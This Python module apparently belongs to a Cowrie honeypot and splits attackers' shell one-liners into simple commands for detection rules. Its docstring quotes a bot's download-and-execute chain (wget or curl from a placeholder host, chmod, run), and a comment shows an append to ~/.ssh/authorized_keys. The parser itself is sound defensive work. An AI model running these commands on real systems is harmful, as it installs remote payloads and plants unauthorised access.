"""Split an attacker's command line into the simple commands it would run.

Bots send whole scripts on one line: `cd /tmp; wget http://x/a || curl -O http://x/a; chmod
+x a; ./a`. Rules need each command on its own, with its arguments and redirections. This
is not a full shell parser, and doesn't need to be: Cowrie never runs anything, so the aim
is to see what was asked for, in the shapes bots really use. It works in one pass over the
text, so a hostile line costs time in proportion to its length.
"""

from __future__ import annotations

from dataclasses import dataclass

# Outside quotes, these end one simple command and start the next. "$(" and "`" open a
# command inside a command; its text is split like the rest.
_SEPARATORS = {";", "&", "|", "\n", "(", ")", "`"}
_REDIRECTS = (">>", ">", "<")


@dataclass(frozen=True, slots=True)
class SimpleCommand:
    argv: tuple[str, ...]
    # Redirections as (operator, target), e.g. (">>", "~/.ssh/authorized_keys").
    redirects: tuple[tuple[str, str], ...] = ()

    @property
    def name(self) -> str:
        """The program, without its path: `/usr/bin/wget` -> `wget`."""
        return self.argv[0].rsplit("/", 1)[-1] if self.argv else ""

    @property
    def args(self) -> tuple[str, ...]:
        return self.argv[1:]

    def text(self) -> str:
        parts = list(self.argv) + [f"{op}{target}" for op, target in self.redirects]
        return " ".join(parts)


def _tokens(line: str) -> list[str | None]:
    """Words, redirect operators, and None where one simple command ends."""
    out: list[str | None] = []
    word: list[str] = []
    in_word = False  # a quoted empty string ("") is still a word
    quote = ""
    i, n = 0, len(line)

    def flush() -> None:
        nonlocal in_word
        if in_word:
            out.append("".join(word))
            word.clear()
            in_word = False

    while i < n:
        ch = line[i]
        if quote == "'":
            if ch == "'":
                quote = ""
            else:
                word.append(ch)
        elif quote == '"':
            if ch == '"':
                quote = ""
            elif ch == "\\" and i + 1 < n and line[i + 1] in '"\\$`':
                i += 1
                word.append(line[i])
            else:
                word.append(ch)
        elif ch in "'\"":
            quote, in_word = ch, True
        elif ch == "\\" and i + 1 < n:
            i += 1
            if line[i] != "\n":  # backslash-newline joins lines
                word.append(line[i])
                in_word = True
        elif ch in " \t\r":
            flush()
        elif ch == "$" and i + 1 < n and line[i + 1] == "(":
            flush()
            out.append(None)
            i += 1
        elif ch == "&" and i + 1 < n and line[i + 1] == ">":
            flush()  # "&>file": both streams to file; the next pass reads the ">"
        elif ch in _SEPARATORS:
            flush()
            out.append(None)
        elif ch in "<>":
            # "2>/dev/null": the stream number before the operator is dropped.
            if word and "".join(word).isdigit():
                word.clear()
                in_word = False
            flush()
            op = ">>" if line.startswith(">>", i) else ch
            i += len(op)
            if i < n and line[i] == "&":
                # "2>&1" or ">&-": a stream copy, not a file. Skip it whole.
                i += 1
                while i < n and (line[i].isdigit() or line[i] == "-"):
                    i += 1
                continue
            out.append(op)
            continue
        else:
            word.append(ch)
            in_word = True
        i += 1
    flush()
    return out


# Programs that run the rest of their arguments as a command. Bots use them to dodge
# a missing tool (busybox wget) or a hangup (nohup), not to change what runs.
_PREFIXES = {"sudo", "nohup", "nice", "exec", "command", "time", "busybox", "env", "setsid"}
_SHELLS = {"sh", "bash", "ash", "dash", "zsh", "ksh"}
MAX_DEPTH = 3


def _c_flag(argv: list[str]) -> int | None:
    """Index of the option that carries -c (`-c`, `-lc`, `-xc`), if a script follows it."""
    for i, arg in enumerate(argv[1:-1], start=1):
        if arg.startswith("-") and not arg.startswith("--") and "c" in arg[1:]:
            return i
    return None


def _unwrap(cmd: SimpleCommand, depth: int) -> list[SimpleCommand]:
    argv = list(cmd.argv)
    while argv:
        name = argv[0].rsplit("/", 1)[-1]
        if name in _PREFIXES:
            argv.pop(0)
            # Their own options (sudo -u root, nice -n 19, env A=B) come before the command.
            while argv and (argv[0].startswith("-") or "=" in argv[0]):
                takes_value = argv.pop(0) in ("-u", "-n", "-g")
                if takes_value and argv:
                    argv.pop(0)
        elif name == "timeout" and len(argv) > 2:
            argv = argv[2:]  # timeout 30 cmd ...
        elif name in _SHELLS and depth < MAX_DEPTH and (flag := _c_flag(argv)) is not None:
            return [cmd] + commands_in(argv[flag + 1], depth + 1)
        else:
            break
    if not argv:
        return [cmd]
    return [SimpleCommand(tuple(argv), cmd.redirects)]


def commands_in(line: str, depth: int = 0) -> list[SimpleCommand]:
    """Like split_commands, with wrappers removed (`busybox wget x` is `wget x`) and the
    script inside `sh -c "..."` split too, up to MAX_DEPTH shells deep. A shell running a
    script is kept as a command as well as what it runs."""
    return [inner for cmd in split_commands(line) for inner in _unwrap(cmd, depth)]


def split_commands(line: str) -> list[SimpleCommand]:
    """Every simple command in the line, in order. Empty pieces are skipped."""
    commands: list[SimpleCommand] = []
    argv: list[str] = []
    redirects: list[tuple[str, str]] = []
    pending: str | None = None

    def end() -> None:
        nonlocal pending
        if argv:
            commands.append(SimpleCommand(tuple(argv), tuple(redirects)))
        argv.clear()
        redirects.clear()
        pending = None

    for token in _tokens(line):
        if token is None:
            end()
        elif token in _REDIRECTS:
            pending = token
        elif pending is not None:
            # "2>&1": the target "&1" isn't a file.
            if not token.startswith("&"):
                redirects.append((pending, token))
            pending = None
        else:
            argv.append(token)
    end()
    return commands
